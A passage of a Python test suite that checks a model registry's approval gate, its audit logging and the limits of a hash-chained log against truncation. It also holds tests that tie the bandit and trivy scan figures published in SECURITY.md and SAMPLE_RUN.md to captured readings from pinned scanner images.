    one, and the one-sentence result would lose its subject.
    """
    paths = m5_result["paths"]
    reaching = [p for p in paths if p["reaches_fleet"]]
    summary = m5_result["summary"]
    assert summary["paths_enumerated"] == len(paths)
    assert summary["paths_that_reach_the_fleet"] == len(reaching)
    over_all = sum(1 for p in paths if p["gate_enforced"])
    assert summary["of_those_gate_enforced"] == sum(
        1 for p in reaching if p["gate_enforced"])
    assert summary["of_those_gate_enforced"] != over_all, (
        "gated and reaching coincide here, so the subset is untested")


def test_m5_reaching_the_fleet_is_answered_by_running_the_fleet():
    """The pointer and the fleet agree except in the frames right after a write.

    A registry whose pointer names a version no robot has polled for yet is
    the only state that tells "did it reach the fleet" apart from "is it
    named in the registry", and a rollout passes through that state.
    """
    promoted = _reg("v1")
    assert promoted.desired == "v1"
    assert m5._reaches(promoted, "v1", ticks=0) is False, (
        "answered from the pointer; no robot has polled yet")
    assert m5._reaches(promoted, "v1") is True
    never = Registry(AuditLog())
    never.models["v1"] = {"weights": [[0.0] * 5] * 3, "lineage": {}}
    assert m5._reaches(never, "v1") is False


def test_m5_a_path_that_never_consults_the_gate_is_not_gated(m5_result):
    """Rollback lands on a version the gate would pass and never asks it.

    That is the state where "the gate ran" and "the pointer holds something
    admissible" disagree, and only there can a measured column be told from a
    typed one. Both readings are False on the direct writes, so those rows
    prove nothing about which question was asked.
    """
    row = next(p for p in m5_result["paths"]
               if p["path"] == "rollback, deliberate bypass")
    assert row["reaches_fleet"] is True
    assert row["gate_enforced"] is False
    reg, _ = common.new_registry()
    good = lineage.make(dataset_manifest="d" * 64, code_sha="c" * 64,
                        config={"a": 1}, container_digest="x" * 64,
                        artifact_sha="a" * 64, metrics={})
    reg.register(0, "v1", [], good)
    reg.approve(1, "v1")
    reg.promote(2, "v1")
    assert reg.admit("v1") is True, (
        "the version rollback lands on has to be one the gate would admit, "
        "or the row reads False for the wrong reason")


def test_m5_the_gate_column_asks_whether_the_gate_ran_and_whether_it_held():
    """Both halves, each in a state where the other says the opposite.

    A path that never called admit is ungated however admissible the pointer
    is. A path that called it and moved the pointer to a version it refuses
    is ungated however loudly it called.
    """
    reg, _ = common.new_registry()
    rec = lineage.make(dataset_manifest="d" * 64, code_sha="c" * 64,
                       config={"a": 1}, container_digest="x" * 64,
                       artifact_sha="a" * 64, metrics={})
    reg.register(0, "v1", [], rec)
    reg.approve(1, "v1")
    with m5._GateWatch(reg) as ran:
        reg.promote(2, "v1")
    assert ran.calls == 1
    assert m5._gate_enforced(ran, reg, "v1") is True

    with m5._GateWatch(reg) as never:
        reg.direct_write(3, "v1")
    assert never.calls == 0
    assert m5._gate_enforced(never, reg, "v1") is False, (
        "the pointer holds an admissible version and the gate never ran")

    reg.register(4, "v9", [], rec)          # registered, never approved
    with m5._GateWatch(reg) as ran2:
        try:
            reg.promote(5, "v9")
        except GateRefusal:
            pass
        reg.desired = "v9"                  # the pointer moved anyway
    assert ran2.calls == 1
    assert m5._gate_enforced(ran2, reg, "v9") is False, (
        "the gate ran and the pointer holds what it refused")


def test_m5_the_gate_watch_puts_the_registry_back():
    """It replaces a method on a live object, and the row keeps using it."""
    reg, _ = common.new_registry()
    assert "admit" not in vars(reg)
    with m5._GateWatch(reg):
        assert "admit" in vars(reg), "nothing was wrapped"
    assert "admit" not in vars(reg), "the wrapper outlived the step"


def test_m5_rollback_accepts_a_version_the_registry_never_saw():
    """The path that is not the design, in the same call that is.

    Skipping the approval gate to return to an already approved version is a
    trade the audit entry records. Accepting a version the registry has never
    seen is not a trade, and `rollback` does both because it checks nothing.
    Asked of the registry directly rather than of the published row, so that a
    registry which started refusing fails this test instead of erroring the
    fixture every other M5 row depends on.
    """
    reg, _ = common.new_registry()
    assert "v-nobody-registered" not in reg.models
    reg.rollback(0, "v-nobody-registered", "incident")
    assert reg.desired == "v-nobody-registered", (
        "rollback refused an unregistered version, so the M5 row is stale")


def test_m5_the_unregistered_rollback_row_says_what_the_registry_does(
        m5_result):
    """The published row, against the behavior the test above pins."""
    row = next(p for p in m5_result["paths"]
               if p["path"] == "rollback to an unregistered version")
    assert row["reaches_fleet"] is True
    assert row["registered"] is False
    assert row["gate_enforced"] is False


def test_m5_a_refused_promotion_leaves_no_record_of_the_attempt(m5_result):
    """The audit column has to ask about the action its row is named for.

    `promote` consults the gate before it appends, so a refused attempt writes
    nothing. What the log holds is the `register` its own setup performed, and
    a column that asks "is there anything in this log" answers yes on the
    strength of the preparation. The state with content is a path whose setup
    logged something and whose own action did not.
    """
    reg, audit = common.new_registry()
    rec = lineage.make(dataset_manifest="d" * 64, code_sha="c" * 64,
                       config={"a": 1}, container_digest="x" * 64,
                       artifact_sha="a" * 64, metrics={})
    reg.register(0, "v9", [], rec)
    # WHICH refusal: the approval gate, not any of promote's other five.
    with pytest.raises(GateRefusal, match="no approval record"):
        reg.promote(1, "v9")
    assert audit.find("register"), "the setup must have logged, or this proves nothing"
    assert not audit.find("promote"), "the refusal wrote a record after all"

    for name in ("promote, not approved", "promote, lineage incomplete"):
        row = next(p for p in m5_result["paths"] if p["path"] == name)
        assert row["audit_entries"] >= 1, name
        assert row["audit_recorded"] is False, (
            "%s reports its setup's entry as its own" % name)


def test_m5_a_write_that_skipped_the_log_is_reported_as_unaudited():
    """One path writes the pointer without writing the log, and says so.

    Asked of two logs that differ only in whether the write was recorded, so
    a column that answers yes without looking is visible here.
    """
    reg, audit = common.new_registry()
    reg.silent_write("v9")
    assert m5._audited(audit, "direct_write") is False
    reg.direct_write(0, "v9")
    assert m5._audited(audit, "direct_write") is True


def test_m5_tamper_evidence_needs_an_entry_after_the_deleted_one():
    """A single-entry log cannot detect the loss of its only entry.

    The direct write to the pointer is that log. It is also the ungated path
    that reaches the fleet, so this row is the one the README sits with.
    """
    one = AuditLog()
    one.append(0, "actor", "direct_write", {"version": "v9"})
    assert m5._tamper_evident(one) is False
    three = AuditLog()
    for i in range(3):
        three.append(i, "actor", "action", {"i": i})
    assert m5._tamper_evident(three) is True


def test_m5_tamper_evidence_is_read_from_verify_and_not_from_the_length():
    """A log with entries in it is not the same as a chained log.

    Length and tamper evidence agree on every log this experiment builds, so
    a column that returns `len(entries) >= 2` publishes the same table. The
    state that separates them is an unchained log: entries in it, and a
    deletion that verify() does not notice.
    """
    class Unchained:
        def __init__(self, n):
            self.entries = [{"seq": i} for i in range(n)]

        def verify(self):
            return True, None

    assert m5._tamper_evident(Unchained(3)) is False, (
        "a log that verifies clean after a deletion is not tamper-evident")
    assert m5._tamper_evident(Unchained(1)) is False
    chained = AuditLog()
    for i in range(3):
        chained.append(i, "actor", "action", {"i": i})
    assert m5._tamper_evident(chained) is True


def test_m5_truncating_a_log_is_undetected_at_every_length(m5_result):
    """The finding, and the reason the two deletion columns are separate.

    A chain is walked forward and each entry is checked against the one
    before it, so a deletion is caught by the entry that FOLLOWED it. The
    newest entry has nothing following it. The interior rows are the control:
    without them "not caught" reads as a broken chain rather than as the
    thing a chain cannot do.
    """
    rows = m5_result["truncation"]
    assert {r["entries"] for r in rows} == {1, 2, 3, 8}
    assert all(r["tail_deletion_detected"] is False for r in rows), (
        "a truncation was caught, so this is not the property it says it is")
    interior = [r for r in rows if r["interior_deletion_detected"] is not None]
    assert len(interior) == 3
    assert all(r["interior_deletion_detected"] for r in interior), (
        "the control failed, so the chain is broken and not merely blind")
    assert m5_result["summary"]["interior_deletion_detected"] == "3 of 3"
    assert m5_result["summary"]["tail_deletion_detected"] == "0 of 4"


def test_m5_the_two_deletion_columns_ask_different_questions():
    """Three log lengths, and both columns asked at each of them.

    A two-entry log is the state where the columns disagree: its oldest entry
    has a successor and its newest does not, so deleting one is caught and
    deleting the other is not. A column that deletes index 1 reports the tail
    answer and calls it the interior one, which made a two-entry log read
    like a one-entry log. The eight-entry case is here because a column that
    answered from the length would agree with both short cases.
    """
    log = AuditLog()
    for i in range(2):
        log.append(i, "actor", "action", {"i": i})
    assert m5._tamper_evident(log) is True
    assert m5._truncation_evident(log) is False
    lone = AuditLog()
    lone.append(0, "actor", "action", {})
    assert m5._tamper_evident(lone) is False, "no entry has a successor"
    assert m5._truncation_evident(lone) is False
    # A long log, because a column that answered from the length would agree
    # with the short cases and diverge here.
    long_log = AuditLog()
    for i in range(8):
        long_log.append(i, "actor", "action", {"i": i})
    assert m5._tamper_evident(long_log) is True
    assert m5._truncation_evident(long_log) is False, (
        "length is not the question; verify() is")


def test_m5_measuring_truncation_leaves_the_log_as_it_found_it():
    """It answers by deleting the newest entry, and later rows read that log."""
    log = AuditLog()
    for i in range(3):
        log.append(i, "actor", "action", {"i": i})
    before = list(log.entries)
    m5._truncation_evident(log)
    assert log.entries == before
    assert log.verify() == (True, None)


def test_m5_measuring_tamper_evidence_leaves_the_log_as_it_found_it():
    """It answers by deleting an entry, and every later row reads that log."""
    log = AuditLog()
    for i in range(3):
        log.append(i, "actor", "action", {"i": i})
    before = list(log.entries)
    m5._tamper_evident(log)
    assert log.entries == before
    assert log.verify() == (True, None)


def test_m5_the_incomplete_record_is_refused_by_the_completeness_gate():
    """The row claims the lineage gate refused it. Which gate matters.

    admit() checks the record's own hash before it checks for missing links,
    so a record blanked without recomputing that hash is refused by the tamper
    check and the completeness gate never runs. The row then reads the same
    whether or not that gate exists.
    """
    rec = lineage.make(dataset_manifest="d" * 64, code_sha="c" * 64,
                       config={"a": 1}, container_digest="x" * 64,
                       artifact_sha="a" * 64, metrics={})
    thin = m5.thin_record(rec)
    assert thin["dataset_manifest"] == ""
    ok, why = lineage.self_check(thin)
    assert ok, "the hash must pass, or the completeness gate is not what refuses"
    # Then actually ask the gate. Establishing that self_check passes is
    # the SETUP for this claim, not the claim: a row that says the record is
    # refused by the completeness gate has to watch it be refused, by name.
    reg = Registry(AuditLog())
    reg.register(0, "v1", [], thin)
    reg.approve(1, "v1")
    with pytest.raises(GateRefusal, match="missing dataset_manifest"):
        reg.promote(2, "v1")
    assert reg.desired is None, "the pointer moved despite the refusal"


def test_the_published_bandit_reading_is_a_run_of_the_pinned_image():
    """The sentence that says WHERE the figures came from is pinned.

    `test_the_published_bandit_figures_are_the_shape_of_the_tree` re-derives
    the COUNTS from the tree, so they cannot go stale, and it says nothing
    about the date or the provenance beside them. SECURITY.md publishes its
    reading as coming from the pinned image on a stated date; a date that
    does not match the run the figures came from is false in the shipped
    tree with no change from anyone.

    The date is only checkable against an artifact of the run, so this checks
    it against bandit's own `generated_at` in security/bandit_reading.json, a
    field the capture script copies verbatim and never computes. The chain
    that closes: an `assert` added anywhere moves the tree's count, the
    counter test then forces SECURITY.md's figures to move, and this test goes
    red until the reading moves, which it can only do by running the image
    again.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    reading = json.loads((root / "security" / "bandit_reading.json").read_text())

    # 1. It names the image the scanner actually runs. A reading that named
    #    some other digest would be a reading of some other tool.
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "capture_bandit", root / "scripts" / "capture_bandit.py")
    cap = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(cap)
    scan = (root / "scripts" / "security_scan.sh").read_text()
    assert cap.image_digest(scan), (
        "security_scan.sh no longer assigns BANDIT=\"...\"")
    assert reading["image"] == cap.image_digest(scan), (
        "the reading was taken from %r and the scanner runs %r"
        % (reading["image"], cap.image_digest(scan)))

    # 2. The reduction is the tool's own output, counted and not composed.
    #    Exercised on a fixture, so the script's two pure functions are pinned
    #    by something other than the file they last wrote.
    sample = cap.reading_from(
        {"generated_at": "2020-01-02T03:04:05Z",
         "results": [{"test_id": "B101", "issue_severity": "LOW"},
                     {"test_id": "B101", "issue_severity": "LOW"},
                     {"test_id": "B603", "issue_severity": "HIGH"}]},
        "img@sha256:abc")
    assert sample["generated_at"] == "2020-01-02T03:04:05Z", (
        "the stamp is not copied verbatim, so the date would be about this "
        "code rather than about the run")
    assert sample["total"] == 3
    assert sample["by_rule"] == {"B101": 2, "B603": 1}
    assert sample["by_severity"] == {"HIGH": 1, "LOW": 2}

    # 3. The reading is internally consistent.
    assert sum(reading["by_rule"].values()) == reading["total"]
    assert sum(reading["by_severity"].values()) == reading["total"]

    # 4. The date in the prose is the date bandit stamped.
    security = re.sub(r"\s+", " ", (root / "SECURITY.md").read_text())
    m = re.search(r"FROM THE PINNED IMAGE, STAMPED (\d{4}-\d{2}-\d{2}) BY BANDIT",
                  security)
    assert m, (
        "SECURITY.md no longer states when the reading was taken, so nothing "
        "here can be stale OR true")
    assert m.group(1) == reading["generated_at"][:10], (
        "SECURITY.md says the reading is from %s and bandit stamped it %s"
        % (m.group(1), reading["generated_at"]))

    # 5. And the figures beside it are the reading's own tallies. Without
    #    this, the date could be honest about a run whose numbers were never
    #    published.
    def figure(pattern, label):
        got = re.search(pattern, security)
        assert got, "SECURITY.md no longer states the %s figure" % label
        token = got.group(1)
        words = {"one": 1, "two": 2, "three": 3, "four": 4, "five": 5,
                 "six": 6, "seven": 7, "eight": 8, "nine": 9, "ten": 10}
        value = words.get(token.lower(), int(token) if token.isdigit() else None)
        assert value is not None, "%s is not a figure: %r" % (label, token)
        return value

    published = {
        "B101": figure(r"(\d+) are B101", "B101"),
        "B311": figure(r"(\w+) are B311", "B311"),
        "B603": figure(r"(\w+) are B603 with (?:\w+) B404", "B603"),
        "B404": figure(r"(?:\w+) are B603 with (\w+) B404", "B404"),
        "B607": figure(r"(\w+) (?:is|are) B607", "B607"),
    }
    assert published == reading["by_rule"], (
        "SECURITY.md publishes %r and the captured reading holds %r"
        % (published, reading["by_rule"]))
    assert figure(r"Bandit reports (\d+) findings", "total") == reading["total"]
    # "all low, none medium and none high" is a severity claim, the half of
    # the paragraph that would matter most if it stopped being true.
    assert set(reading["by_severity"]) == {"LOW"}, (
        "SECURITY.md says all findings are low and the reading holds %r"
        % reading["by_severity"])


def test_the_sample_run_bandit_block_is_the_same_run_as_the_reading():
    """The bandit block in SAMPLE_RUN.md is the same run as the reading.

    It is the fourth place the bandit figures are published. The block
    carries, inside one fenced block presented as the capture of a single
    run:

        Total issues by severity: low N, medium 0, high 0.
        By test: B101 xN, B311 xN, B404 xN, B603 xN, B607 xN.

    The second line must sum to the first. Both lines come out of one bandit
    invocation, so no real capture can disagree with itself that way; a block
    that does has been hand-edited. The reading, `security/bandit_reading.json`
    and SECURITY.md's prose must tell the same story as the block.

    A figure published in four places with a chain joining only three of them
    is a figure with an island, and the island is where a false sentence
    lands. `test_the_sample_run_capture_is_of_this_tree` takes the severity
    TOTAL and `B101` out of the block and never looks at the other four rules,
    so B311, B404, B603 and B607 are held here.

    This test holds the block two ways, and the first needs no other file:
    the breakdown must SUM TO the total stated one line above it, which is a
    property of any honest capture of any run; and every rule tally must equal
    the artifact of the pinned run, which ties it to the tool.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    capture = (root / "SAMPLE_RUN.md").read_text()
    reading = json.loads((root / "security" / "bandit_reading.json").read_text())

    totals = re.search(
        r"Total issues by severity: low (\d+), medium (\d+), high (\d+)",
        capture)
    assert totals, "SAMPLE_RUN.md no longer shows the bandit severity totals"
    breakdown = re.search(r"By test: (B\d+ x\d+(?:, B\d+ x\d+)*)\.", capture)
    assert breakdown, "SAMPLE_RUN.md no longer shows the per-test breakdown"

    published = {rule: int(n) for rule, n in
                 re.findall(r"(B\d+) x(\d+)", breakdown.group(1))}
    assert published, "the per-test line parsed to nothing: %r" % (
        breakdown.group(1),)

    # 1. The block agrees with itself. The itemized lines sum to the stated
    #    total, which needs no second file to compare against: one bandit
    #    run cannot report a count and then enumerate fewer of them.
    low, medium, high = (int(g) for g in totals.groups())
    assert sum(published.values()) == low + medium + high, (
        "SAMPLE_RUN.md's bandit block contradicts itself: it states %d "
        "findings (low %d, medium %d, high %d) and then enumerates %d of "
        "them as %r. Both lines come from one run and cannot disagree."
        % (low + medium + high, low, medium, high, sum(published.values()),
           published))

    # 2. The block is the same run the reading records, for every rule and
    #    not just B101. The reading is written by scripts/capture_bandit.py from the
    #    tool's own JSON, so this is the capture joined to the artifact.
    assert published == reading["by_rule"], (
        "SAMPLE_RUN.md enumerates %r and the captured reading of the pinned "
        "image holds %r; the capture is of a different tree or was edited"
        % (published, reading["by_rule"]))
    assert low == reading["by_severity"].get("LOW", 0), (
        "SAMPLE_RUN.md reports %d low findings and the reading holds %d"
        % (low, reading["by_severity"].get("LOW", 0)))
    assert medium == 0 and high == 0 and set(reading["by_severity"]) == {"LOW"}, (
        "SAMPLE_RUN.md claims no medium and no high, and the reading holds %r"
        % reading["by_severity"])

    # The sentence under the block is part of the claim. The block is
    # condensed, and the file says exactly what was dropped: the per-finding
    # source snippets. That sentence is read so it cannot be extended to say
    # the medium findings were omitted too, one line under `medium 0`, with
    # every figure still matching the reading.
    tail = re.search(r"By test: B\d+ x\d+[^\n]*\n(.*?)```", capture, re.S)
    assert tail, "SAMPLE_RUN.md no longer explains what the bandit block omits"
    prose = tail.group(1)
    for word in ("medium", "high"):
        assert not re.search(r"\b%s\b" % word, prose, re.I), (
            "the sentence under the bandit block mentions %s findings while "
            "the block reports none: %r" % (word, prose.strip()))
    assert "source snippets" in prose, (
        "the block no longer names what it condensed, so 'condensed' has "
        "stopped being a statement a reader can check")

    # 3. And the line above the tallies. SAMPLE_RUN.md publishes "N lines of
    #    code scanned" above them. It is not re-derivable in the standard
    #    library (bandit's `loc` is bandit's own accounting of what it
    #    parsed, not a line count), so it is held to the reading, which
    #    copies the tool's `metrics._totals.loc`.
    scanned = re.search(r"(\d+) lines of code scanned", capture)
    assert scanned, "SAMPLE_RUN.md no longer shows the lines-of-code figure"
    assert reading.get("loc") is not None, (
        "the reading carries no `loc`, so the figure in SAMPLE_RUN.md is "
        "unanchored again -- re-capture with scripts/capture_bandit.py")
    assert int(scanned.group(1)) == reading["loc"], (
        "SAMPLE_RUN.md says %s lines of code were scanned and the reading of "
        "the pinned run holds %d" % (scanned.group(1), reading["loc"]))


def _capture_scan():
    import importlib.util
    root = pathlib.Path(__file__).resolve().parent.parent
    spec = importlib.util.spec_from_file_location(
        "capture_scan", root / "scripts" / "capture_scan.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_the_sample_run_header_dates_the_capture_it_describes():
    """The SAMPLE_RUN.md header dates the capture it describes.

    The header says "Captured <date>" and carves out exactly one exception to
    "every block below is that command's own output": condensation, not age.
    The blocks are kept current by tests, and every time a gate forces a
    block to be re-taken the date above it ages unless something ties it to
    the run.

    The date is tied to an artifact of a run rather than to memory:
    bandit's own `generated_at`, which `scripts/capture_bandit.py` copies
    verbatim and which can only move by running the pinned image again.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    capture = (root / "SAMPLE_RUN.md").read_text()
    reading = json.loads((root / "security" / "bandit_reading.json").read_text())

    m = re.search(r"^Captured (\d{4}-\d{2}-\d{2}) on ", capture, re.M)
    assert m, "SAMPLE_RUN.md no longer dates its capture"

    # Either calendar date of the same instant. bandit stamps `generated_at`
    # in UTC, and this machine is America/Chicago, so a capture taken any
    # evening after 19:00 local is stamped the NEXT day. The comparison
    # accepts the stamp's date in UTC or in this machine's own zone, which
    # are the two honest names for one moment. It keeps its teeth: both come
    # from the tool's stamp, so the header still cannot move without a real
    # run.
    import datetime as _dt
    stamped = _dt.datetime.fromisoformat(
        reading["generated_at"].replace("Z", "+00:00"))
    allowed = {stamped.date().isoformat(),
               stamped.astimezone().date().isoformat()}
    assert m.group(1) in allowed, (
        "SAMPLE_RUN.md says it was captured %s and the bandit block in it is "
        "a run stamped %s, which is %s in UTC and %s here. Re-capture the "
        "file, or the date describes a different day's tree than the blocks "
        "under it."
        % (m.group(1), reading["generated_at"],
           stamped.date().isoformat(), stamped.astimezone().date().isoformat()))

    # The file says the date moves, so a reader is not invited to treat it
    # as the day the project was frozen. Without this the sentence above can
    # be satisfied by a date that merely happens to match today.
    assert "THIS DATE IS THE DATE OF THE MOST RECENT RE-CAPTURE" in capture, (
        "SAMPLE_RUN.md no longer explains that its capture date moves")


def test_the_sample_run_sweep_block_itemizes_every_entry_it_counts():
    """The capture's sweep body is checked against the totals around it.

    SAMPLE_RUN.md says of itself that every block is the command's own output
    and that nothing in it is retyped. Its mutation-sweep block states a total
    in prose above the list and repeats it as "N of N caught" below; both must
    agree with the LIST BETWEEN THEM, because counts updated by substitution
    can leave the body short.

    The reader is the reason: `test_the_sample_run_capture_is_of_this_tree`
    pulls the numeric tokens out of this block, the prose total and the two
    in "N of N", and compares them to `len(MUTATIONS)`. It never looks at the
    list those numbers summarize, so the block could be short by any amount
    at all.

    This counts the body, and checks the names and not only the count. A
    count alone is satisfied by twelve duplicated lines; the entries a sweep
    prints are its entry names, so the set is what must match.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    capture = (root / "SAMPLE_RUN.md").read_text()
    names = [e["name"] for e in _load_script("mutation_suite").MUTATIONS]

    m = re.search(r"(\d+) mutations, each with its own named test\n\n"
                  r"(.*?)\n\n(\d+) of (\d+) caught", capture, re.S)
    assert m, "SAMPLE_RUN.md no longer shows the mutation sweep block"
    stated, body, caught, total = (m.group(1), m.group(2),
                                   m.group(3), m.group(4))
    itemized = [l for l in body.splitlines() if l.strip()]

    assert len(itemized) == len(names), (
        "SAMPLE_RUN.md's sweep block states %s mutations and %s of %s caught, "
        "and itemizes %d lines. A real run prints one line per entry, so this "
        "block is not the output it says it is."
        % (stated, caught, total, len(itemized)))

    # AND THE NAMES, because a count is satisfied by any set of lines. Each
    # printed line begins with the entry name in a fixed-width field.
    printed = set()
    for line in itemized:
        text = line.strip()
        match = [n for n in names if text.startswith(n)]
        assert match, (
            "a line in the sweep capture names no mutation entry: %r" % text)
        printed.add(max(match, key=len))
    assert printed == set(names), (
        "the sweep capture does not name every entry. Missing: %s. Extra "
        "lines naming nothing are caught above."
        % sorted(set(names) - printed))


def test_the_published_trivy_reading_is_a_run_of_the_pinned_image():
    """trivy's prose is held to an artifact of the pinned run, as bandit's is.

    Trivy's counts in SECURITY.md are held to `security/trivy_reading.json`,
    which `scripts/capture_scan.py` writes from the tool's own report.

    What this is not. It is a consistency check between two files in this
    repository, and SECURITY.md says so in as many words. Unlike bandit's
    per-rule counts, no half of a Trivy reading is re-derivable from the tree
    without running the image, because a misconfiguration is a judgment of the
    tool's policy bundle. The test pins the document to the artifact; only
    running the scanner pins the artifact to reality.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    reading = json.loads((root / "security" / "trivy_reading.json").read_text())
    cap = _capture_scan()
    scan = (root / "scripts" / "security_scan.sh").read_text()

    # 1. The image is the one the scanner runs, and it is a digest.
    #    Exercised on fixtures and not only on the real file. security_scan.sh
    #    holds a digest, so the guard and no guard return the same string on
    #    it. A check that only ever sees the passing input pins nothing; these
    #    are the inputs the guard exists for.
    assert cap.image_digest('TRIVY="aquasec/trivy:latest"', "TRIVY") is None, (
        "a moving tag was accepted as a pinned image, so a reading could call "
        "`trivy:latest` a digest with every gate green")
    assert cap.image_digest('TRIVY="$SOME_TAG"', "TRIVY") is None
    assert cap.image_digest(
        'TRIVY="x@sha256:' + "a" * 64 + '"', "TRIVY") is not None
    assert cap.image_digest('GITLEAKS="zricethezav/gitleaks:v8"',
                            "GITLEAKS") is None
    # `sha256` as a substring is not a digest. Weakening the test from
    # `"@sha256:" not in ref` to `"sha256" not in ref` is one character and
    # survives fixtures that do not contain the word at all. A registry tag
    # may.
    assert cap.image_digest('TRIVY="aquasec/trivy:sha256-nightly"',
                            "TRIVY") is None, (
        "a tag merely containing 'sha256' was accepted as a pinned digest")
    # The assignment must be live, not commented out. Dropping the `^\s*`
    # line anchor makes the regex match inside a comment, so a superseded pin
    # left in the file would be published as the image the scanner runs.
    two_pins = ('# old pin, superseded:\n'
                '#TRIVY="aquasec/trivy@sha256:' + "0" * 64 + '"\n'
                'TRIVY="aquasec/trivy@sha256:' + "9" * 64 + '"\n')
    got = cap.image_digest(two_pins, "TRIVY")
    assert got and got.endswith("9" * 64), (
        "a commented-out pin was read as the live one: %r" % (got,))
    # It reads the right variable. One regex serving both tools could
    # return trivy's digest for a gitleaks reading and both equality checks
    # above would still hold, because both files would name the same image.
    two = 'TRIVY="t@sha256:%s"\nGITLEAKS="g@sha256:%s"' % ("a" * 64, "b" * 64)
    assert cap.image_digest(two, "TRIVY").startswith("t@"), (
        "image_digest does not distinguish the two assignments")
    assert cap.image_digest(two, "GITLEAKS").startswith("g@")

    assert cap.image_digest(scan, "TRIVY"), (
        "security_scan.sh no longer assigns TRIVY= an @sha256: digest")
    assert reading["image"] == cap.image_digest(scan, "TRIVY"), (
        "the reading was taken from %r and the scanner runs %r"
        % (reading["image"], cap.image_digest(scan, "TRIVY")))

    # 2. The reduction counts failures and not rows. Trivy reports PASS rows
    #    in the same array; a reading that counted every row would publish a
    #    number that grows as the tree gets safer, which is the one arithmetic
    #    mistake here that would look like good news.
    sample = cap.trivy_reading(
        {"CreatedAt": "2020-01-02T03:04:05Z",
         "Results": [{"Target": "a.tf", "Misconfigurations": [
             {"Status": "FAIL", "Severity": "HIGH", "ID": "AWS-0001"},
             {"Status": "PASS", "Severity": "LOW", "ID": "AWS-0002"},
             {"Status": "FAIL", "Severity": "HIGH", "ID": "AWS-0001"}]}]},
        "img@sha256:abc")
    assert sample["total"] == 2, (
        "PASS rows are being counted as findings: %r" % (sample,))
    assert sample["by_id"] == {"AWS-0001": 2}
    assert sample["by_severity"] == {"HIGH": 2}
    assert sample["generated_at"] == "2020-01-02T03:04:05Z", (
        "the stamp is not copied verbatim, so the date would be about this "
        "code rather than about the run")

    # 3. The reading is internally consistent.
    assert sum(reading["by_severity"].values()) == reading["total"]
    assert sum(reading["by_id"].values()) == reading["total"]

    # 4. The date in the prose is the date Trivy stamped.
    security = re.sub(r"\s+", " ", (root / "SECURITY.md").read_text())
    m = re.search(
        r"THIS READING IS FROM THE PINNED IMAGE, STAMPED (\d{4}-\d{2}-\d{2}) "
        r"BY TRIVY", security)
    assert m, "SECURITY.md no longer states when the trivy reading was taken"
    assert m.group(1) == reading["generated_at"][:10], (
        "SECURITY.md says the trivy reading is from %s and trivy stamped it %s"
        % (m.group(1), reading["generated_at"]))

    # 5. And the figures beside it. The severity claim is the one CI depends
    #    on: SECURITY.md says the floor is MEDIUM because the clean tree has
    #    no MEDIUM findings, so a reading that grew one would make the CI
    #    gate's own justification false.
    m = re.search(r"Trivy reports (\d+) misconfigurations on the clean tree, "
                  r"both LOW, and none at MEDIUM, HIGH or CRITICAL", security)
    assert m, "SECURITY.md no longer states the trivy figures"
    assert int(m.group(1)) == reading["total"], (
        "SECURITY.md publishes %s trivy findings and the reading holds %d"
        % (m.group(1), reading["total"]))
    assert set(reading["by_severity"]) == {"LOW"}, (
        "SECURITY.md says none at MEDIUM, HIGH or CRITICAL and the reading "
        "holds %r -- the CI floor's own justification is now false"
        % reading["by_severity"])

    # 6. The two accepted findings are the two the reading holds. A third
    #    finding appearing, or one of these being silently fixed, must move
    #    the "accepted rather than fixed" section rather than sit unremarked.
    assert set(reading["by_id"]) == {"AWS-0017", "AWS-0089"}, (
        "the reading holds %r and SECURITY.md accepts AWS-0017 and AWS-0089"
        % sorted(reading["by_id"]))
    for rule in ("AWS-0017", "AWS-0089"):
        assert rule in security, (
            "%s is in the trivy reading and SECURITY.md no longer names it, "
            "so an accepted finding has stopped being disclosed" % rule)
    # The module each one is in. The reading records a target path per rule
    # and SECURITY.md names the same modules in prose; they are tied, so
    # `where.setdefault(...)` becoming `where[...] =`, first-wins to
    # last-wins, cannot move the published attribution unnoticed.
    for rule, module in (("AWS-0017", "network"), ("AWS-0089", "storage")):
        target = reading["targets"][rule]
        assert "modules/%s" % module in target, (
            "the reading puts %s in %r and SECURITY.md attributes it to "
            "terraform/modules/%s" % (rule, target, module))
        assert "terraform/modules/%s" % module in security, (
            "SECURITY.md no longer attributes %s to modules/%s" % (rule, module))


def test_the_scan_capture_refuses_rather_than_writing_a_reading_it_cannot_trust(tmp_path, monkeypatch):
    """capture_scan.py's main() is executed, and every refusal in it is pinned.

    The two reading tests exercise `image_digest`, `trivy_reading` and
    `gitleaks_reading`, the pure functions, and not `main()`. Deleting the "a
    tool that stamps its report must have stamped this one" guard would leave
    both gates green while the script wrote a reading from a hand-written file
    with no timestamp.

    A refusal that nothing exercises is a refusal that can be deleted. Each
    case below asserts BOTH the exit status AND that no reading was written,
    because a guard that returns 2 after writing the file has already done the
    damage the guard exists to prevent.
    """
    cap = _capture_scan()
    out = tmp_path / "security"
    monkeypatch.setattr(cap, "SECURITY", out)
    # ROOT too: main() prints the written path relative to it, so leaving it
    # pointed at the real repository raises and does not refuse, and a
    # traceback is the thing this script's refusals exist to avoid.
    monkeypatch.setattr(cap, "ROOT", tmp_path)

    def run(*argv):
        monkeypatch.setattr(cap.sys, "argv", ["capture_scan.py", *argv])
        return cap.main()

    written = lambda: sorted(q.name for q in out.glob("*.json")) if out.exists() else []

    assert run() == 2, "no arguments must be refused"
    assert run("trivy") == 2, "a tool with no report path must be refused"
    assert run("banana", str(tmp_path / "x.json")) == 2, "an unknown tool must be refused"
    assert run("trivy", str(tmp_path / "absent.json")) == 2, (
        "a missing report -- what a failed docker run leaves -- must be refused")

    truncated = tmp_path / "truncated.json"
    truncated.write_text('{"Results": [')
    assert run("trivy", str(truncated)) == 2, (
        "a truncated report -- what a docker run that died part-way leaves -- "
        "must be refused")

    # The stamp guard, since Trivy stamps its reports; a trivy-shaped file
    # with no CreatedAt is not the output of a trivy run, and recording it
    # would publish a reading with no date for a tool that has one.
    nostamp = tmp_path / "nostamp.json"
    nostamp.write_text('{"Results": [{"Target": "k8s/fleet.yaml", '
                       '"Class": "config"}]}')
    assert run("trivy", str(nostamp)) == 2, (
        "a trivy report with no CreatedAt was accepted, so the reading would "
        "carry no date for a tool that stamps every run")
